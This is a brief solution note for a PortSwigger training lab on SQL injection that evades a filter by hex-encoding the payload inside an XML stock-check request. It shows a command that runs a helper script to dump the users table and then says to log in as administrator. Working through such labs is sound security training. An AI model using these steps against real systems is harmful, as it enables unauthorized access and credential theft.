# SQL injection with filter bypass via XML encoding

https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding

## Exploit

1. python -m lib.sqli.union <lab-url> --path /product/stock --body '<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>' --tag productId --prefix 1 --encode hex --mode dump
2. The script prints the users table; log in as administrator with the recovered password.
